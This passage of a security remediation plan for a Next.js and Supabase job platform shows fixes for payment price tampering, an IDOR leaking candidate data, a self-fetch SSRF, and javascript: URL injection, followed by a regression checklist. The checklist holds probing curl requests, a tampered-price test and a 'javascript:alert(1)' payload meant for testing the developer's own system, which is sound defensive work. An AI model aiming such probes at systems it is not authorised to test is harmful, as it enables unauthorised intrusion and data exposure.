    maxJobs: 1,
  },
  recruiter_pro: {
    name: "Recruiter Pro",
    pricePaise: 99900, // ₹999
    monthsValid: 1,
    dailyApplications: 0,
    dailyAiCalls: 200,
    maxJobs: 50,
  },
} as const;
```

---

### 9.2 Server-Derived Pricing ([`app/api/payment/initiate/route.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/payment/initiate/route.ts))

Eliminate client-provided pricing tampering:

```typescript
// INSTEAD OF: const { plan, amount, planName } = await req.json();
const { plan } = await req.json();

const catalog = profileType === "recruiter" ? RECRUITER_PLANS : CANDIDATE_PLANS;
if (!plan || !Object.prototype.hasOwnProperty.call(catalog, plan)) {
  return NextResponse.json({ error: "Invalid subscription plan requested" }, { status: 400 });
}

const planDetails = catalog[plan as keyof typeof catalog];
const validatedAmount = (planDetails.pricePaise / 100).toFixed(2);
const validatedPlanName = planDetails.name;

// Compute SHA-512 Hash with strictly server-verified amount
const hashString = `${merchantKey}|${txnId}|${validatedAmount}|${validatedPlanName}|${firstName}|${email}|${plan}||||||||||${salt}`;
const hash = crypto.createHash("sha512").update(hashString).digest("hex");
```

---

### 9.3 IDOR Fix in Recruiter Application Review ([`app/api/recruiter/applications/[jobId]/route.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/recruiter/applications/[jobId]/route.ts))

Enforce recruiter ownership over the job before releasing candidate PII:

```typescript
// 1. Resolve recruiter record from authenticated user
const { data: recruiter } = await supabaseAdmin
  .from("recruiters")
  .select("id")
  .eq("user_id", user.id)
  .single();

if (!recruiter) {
  return NextResponse.json({ error: "Unauthorized: Recruiter profile required" }, { status: 403 });
}

// 2. Verify that the requested jobId belongs to this recruiter
const { data: job } = await supabaseAdmin
  .from("jobs")
  .select("id")
  .eq("id", params.jobId)
  .eq("recruiter_id", recruiter.id)
  .maybeSingle();

if (!job) {
  return NextResponse.json({ error: "Job not found or access denied" }, { status: 404 });
}

// 3. Return applications with a strict column allowlist (no select *)
const { data: applications, error } = await supabaseAdmin
  .from("job_applications")
  .select(`
    id,
    status,
    applied_at,
    candidates:candidate_id (
      id,
      phone,
      college,
      cgpa,
      skills,
      experience_years
    )
  `)
  .eq("job_id", params.jobId)
  .order("applied_at", { ascending: false });
```

---

### 9.4 Removal of Self-Fetch SSRF ([`app/api/extract-resume/route.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/extract-resume/route.ts))

Delete `fetch(new URL('/api/extract-resume-skills', ...))` which forwards user headers. Call the skill extractor module directly in-process:

```typescript
// INSTEAD OF:
// const res = await fetch(`${origin}/api/extract-resume-skills`, { headers: { cookie } });

// DIRECT IN-PROCESS CALL:
import { extractSkillsFromText } from "@/lib/gemini";

const skillsResult = await extractSkillsFromText(parsedText);
```

---

### 9.5 Safe Protocol Validation for `apply_url`

Prevent `javascript:` and data URI injection:

```typescript
export function sanitizeApplyUrl(url: string | null | undefined): string | null {
  if (!url) return null;
  try {
    const parsed = new URL(url.trim());
    if (parsed.protocol === "http:" || parsed.protocol === "https:") {
      return parsed.toString();
    }
    return null;
  } catch {
    return null;
  }
}
```

---

## 10. Regression & Verification Checklist

Execute these manual assertions before deploying:

- [ ] **Anon Key Validation:**
  ```bash
  # Attempt to select from candidates with the new public anon key (Must return 401 or empty array, NOT all PII)
  curl "https://<PROJECT-REF>.supabase.co/rest/v1/candidates?select=*" \
    -H "apikey: <NEXT_PUBLIC_SUPABASE_ANON_KEY>"
  ```
- [ ] **AI Rate Limiting (Unauthenticated):**
  ```bash
  # POST to /api/copilot/chat without cookie (Must return 401 Unauthorized immediately)
  curl -i -X POST "http://localhost:3000/api/copilot/chat" \
    -H "Content-Type: application/json" \
    -d '{"messages":[{"content":"test"}]}'
  ```
- [ ] **Payment Price Tampering:**
  ```bash
  # POST to /api/payment/initiate with amount: "1.00" for "ultra" plan (Must ignore client amount and return hash with ₹399.00)
  ```
- [ ] **IDOR Check on Applications:**
  ```bash
  # As Recruiter A, query /api/recruiter/applications/<Job_Of_Recruiter_B> (Must return 404/403)
  ```
- [ ] **JavaScript Scheme Blocking:**
  ```bash
  # View job card where apply_url is javascript:alert(1) (Must render disabled or fallback button, never execute script)
  ```
- [ ] **Compliance Pages:**
  - Visit `http://localhost:3000/terms` (Renders terms of service)
  - Visit `http://localhost:3000/privacy` (Renders privacy policy conforming to DPDP Act 2023)
  - Visit `http://localhost:3000/refund-policy` (Renders 5–7 day refund clause required by PayU)
